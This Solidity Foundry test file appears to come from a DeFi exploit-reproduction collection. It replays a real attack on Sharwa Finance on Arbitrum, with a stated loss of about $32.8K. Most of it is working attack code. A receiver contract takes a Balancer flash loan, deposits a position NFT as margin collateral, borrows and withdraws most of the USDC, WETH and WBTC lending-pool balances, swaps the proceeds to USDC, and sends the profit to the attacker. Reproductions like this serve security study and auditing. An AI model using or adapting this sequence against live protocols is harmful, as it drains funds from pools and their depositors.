// SPDX-License-Identifier: MIT
pragma solidity ^0.8.13;

import {Test} from "forge-std/Test.sol";
import {IERC20} from "forge-std/interfaces/IERC20.sol";

interface ISharwaPositionNFT {
    function safeTransferFrom(address from, address to, uint256 tokenId) external;
    function approve(address to, uint256 tokenId) external;
}

interface ISharwaMarginAccountNFT {
    function createMarginAccount() external returns (uint256);
}

interface ISharwaAccountActions {
    function provideERC721(uint256 accountId, address token, uint256 tokenId) external;
    function borrow(uint256 accountId, address token, uint256 amount) external;
    function withdrawERC20(uint256 accountId, address token, uint256 amount) external;
}

interface ISharwaBalancerVault {
    function flashLoan(
        address recipient,
        address[] calldata tokens,
        uint256[] calldata amounts,
        bytes calldata userData
    ) external;
}

interface ISharwaUniswapV3Router {
    struct ExactInputSingleParams {
        address tokenIn;
        address tokenOut;
        uint24 fee;
        address recipient;
        uint256 deadline;
        uint256 amountIn;
        uint256 amountOutMinimum;
        uint160 sqrtPriceLimitX96;
    }

    function exactInputSingle(ExactInputSingleParams calldata params) external payable returns (uint256 amountOut);
}

// @KeyInfo - Total Lost : ~$32.8K
// Attack Tx : https://arbiscan.io/tx/0x05cfcfe9bdf8d19aaea3ba417e6559aee37c82120974e75335d06e56030f4dad
// Attacker : https://arbiscan.io/address/0x4551835e7C40d2A3D407C89D6a91eFF98285C681
// Vulnerable Contract : https://arbiscan.io/address/0x5Fe380D68fEe022d8acd42dc4D36FbfB249a76d5
contract SharwaFinanceTest is Test {
    bytes32 internal constant TX_HASH = 0x05cfcfe9bdf8d19aaea3ba417e6559aee37c82120974e75335d06e56030f4dad;
    address internal constant EXPLOITER = 0x4551835e7C40d2A3D407C89D6a91eFF98285C681;
    address internal constant ORIGINAL_POSITION_RECEIVER = 0x7E3C13314cEefc7578242D5EAe9Ed4DcBeB8D377;
    uint256 internal constant POSITION_ID = 16_129;
    ISharwaPositionNFT internal constant SHARWA_POSITION_NFT =
        ISharwaPositionNFT(0x5Fe380D68fEe022d8acd42dc4D36FbfB249a76d5);
    IERC20 internal constant USDC = IERC20(0xaf88d065e77c8cC2239327C5EDb3A432268e5831);

    function setUp() public {
        vm.createSelectFork("arb", TX_HASH);
        vm.label(EXPLOITER, "Exploiter");
        vm.label(ORIGINAL_POSITION_RECEIVER, "Original Position Receiver");
        vm.label(address(SHARWA_POSITION_NFT), "Sharwa Position NFT");
        vm.label(address(USDC), "USDC");
    }

    function testExploit() public {
        emit log_named_decimal_uint("[Begin] Attacker USDC before exploit", USDC.balanceOf(EXPLOITER), 6);
        attack();
        emit log_named_decimal_uint("[End] Attacker USDC after exploit", USDC.balanceOf(EXPLOITER), 6);
    }

    function attack() public {
        uint256 beforeUsdc = USDC.balanceOf(EXPLOITER);
        SharwaFinanceExploitReceiver receiver = new SharwaFinanceExploitReceiver(EXPLOITER);
        vm.label(address(receiver), "Sharwa Exploit Receiver");

        vm.prank(EXPLOITER, EXPLOITER);
        SHARWA_POSITION_NFT.safeTransferFrom(EXPLOITER, address(receiver), POSITION_ID);

        assertEq(USDC.balanceOf(EXPLOITER) - beforeUsdc, 32_850_892_483);
    }
}

contract SharwaFinanceExploitReceiver {
    bytes4 internal constant ERC721_RECEIVED = 0x150b7a02;
    uint24 internal constant UNISWAP_FEE = 500;
    uint256 internal constant DEADLINE = 1_777_630_927;
    uint256 internal constant FLASH_LOAN_AMOUNT = 22_000_000_000;
    uint256 internal constant POSITION_ID = 16_129;
    uint256 internal constant BPS = 10_000;

    address internal constant BALANCER_VAULT = 0xBA12222222228d8Ba445958a75a0704d566BF2C8;
    ISharwaUniswapV3Router internal constant UNISWAP_ROUTER =
        ISharwaUniswapV3Router(0xE592427A0AEce92De3Edee1F18E0157C05861564);
    ISharwaPositionNFT internal constant POSITION_NFT = ISharwaPositionNFT(0x5Fe380D68fEe022d8acd42dc4D36FbfB249a76d5);
    ISharwaMarginAccountNFT internal constant MARGIN_ACCOUNT_NFT =
        ISharwaMarginAccountNFT(0x7FBcAAd6DE35F10121707509050035ff9Ec8dAfd);
    ISharwaAccountActions internal constant SHARWA_ACTIONS =
        ISharwaAccountActions(0x5b2f774050d590d54165872E4297cF9D2D90eD54);

    IERC20 internal constant USDC = IERC20(0xaf88d065e77c8cC2239327C5EDb3A432268e5831);
    IERC20 internal constant USDC_E = IERC20(0xFF970A61A04b1cA14834A43f5dE4533eBDDB5CC8);
    IERC20 internal constant WETH = IERC20(0x82aF49447D8a07e3bd95BD0d56f35241523fBab1);
    IERC20 internal constant WBTC = IERC20(0x2f2a2543B76A4166549F7aaB2e75Bef0aefC5B0f);

    address internal constant USDC_POOL = 0xA4113Ac6Cc41141B819f34d81F6ccdabcA07AecF;
    address internal constant WETH_POOL = 0x2839851d52e4dce3c714D199716b5f0fc9dbbaAa;
    address internal constant WBTC_POOL = 0x6302e6683422cAFdC48fBA98309b559AABa95386;

    address internal immutable OWNER;

    constructor(address owner_) {
        OWNER = owner_;
    }

    function onERC721Received(address, address from, uint256 tokenId, bytes calldata) external returns (bytes4) {
        if (msg.sender == address(POSITION_NFT) && from == OWNER && tokenId == POSITION_ID) {
            address[] memory tokens = new address[](1);
            tokens[0] = address(USDC);

            uint256[] memory amounts = new uint256[](1);
            amounts[0] = FLASH_LOAN_AMOUNT;

            ISharwaBalancerVault(BALANCER_VAULT).flashLoan(address(this), tokens, amounts, abi.encode(tokenId));
        }

        return ERC721_RECEIVED;
    }

    function receiveFlashLoan(
        address[] calldata tokens,
        uint256[] calldata amounts,
        uint256[] calldata feeAmounts,
        bytes calldata userData
    ) external {
        uint256 positionId = abi.decode(userData, (uint256));

        _approve(USDC, address(UNISWAP_ROUTER), type(uint256).max);
        _swap(address(USDC), address(USDC_E), amounts[0]);

        uint256 accountId = MARGIN_ACCOUNT_NFT.createMarginAccount();
        POSITION_NFT.approve(address(SHARWA_ACTIONS), positionId);
        SHARWA_ACTIONS.provideERC721(accountId, address(POSITION_NFT), positionId);

        _borrowWithdraw(accountId, address(USDC), USDC_POOL, 7_500);
        _swap(address(USDC), address(USDC_E), USDC.balanceOf(address(this)));

        _borrowWithdraw(accountId, address(WETH), WETH_POOL, 7_000);
        _borrowWithdraw(accountId, address(WBTC), WBTC_POOL, 7_000);

        _approve(WETH, address(UNISWAP_ROUTER), type(uint256).max);
        _approve(WBTC, address(UNISWAP_ROUTER), type(uint256).max);
        _swap(address(WETH), address(USDC), WETH.balanceOf(address(this)));
        _swap(address(WBTC), address(USDC), WBTC.balanceOf(address(this)));

        _approve(USDC_E, address(UNISWAP_ROUTER), type(uint256).max);
        _swap(address(USDC_E), address(USDC), USDC_E.balanceOf(address(this)));

        _transfer(USDC, BALANCER_VAULT, amounts[0] + feeAmounts[0]);
        _transfer(USDC, OWNER, USDC.balanceOf(address(this)));
    }

    function _borrowWithdraw(uint256 accountId, address token, address pool, uint256 bps) internal {
        uint256 amount = IERC20(token).balanceOf(pool) * bps / BPS;
        SHARWA_ACTIONS.borrow(accountId, token, amount);
        SHARWA_ACTIONS.withdrawERC20(accountId, token, amount);
    }

    function _swap(address tokenIn, address tokenOut, uint256 amountIn) internal returns (uint256) {
        return UNISWAP_ROUTER.exactInputSingle(
            ISharwaUniswapV3Router.ExactInputSingleParams({
                tokenIn: tokenIn,
                tokenOut: tokenOut,
                fee: UNISWAP_FEE,
                recipient: address(this),
                deadline: DEADLINE,
                amountIn: amountIn,
                amountOutMinimum: 0,
                sqrtPriceLimitX96: 0
            })
        );
    }

    function _approve(IERC20 token, address spender, uint256 amount) internal {
        require(token.approve(spender, amount), "approve failed");
    }

    function _transfer(IERC20 token, address to, uint256 amount) internal {
        require(token.transfer(to, amount), "transfer failed");
    }
}
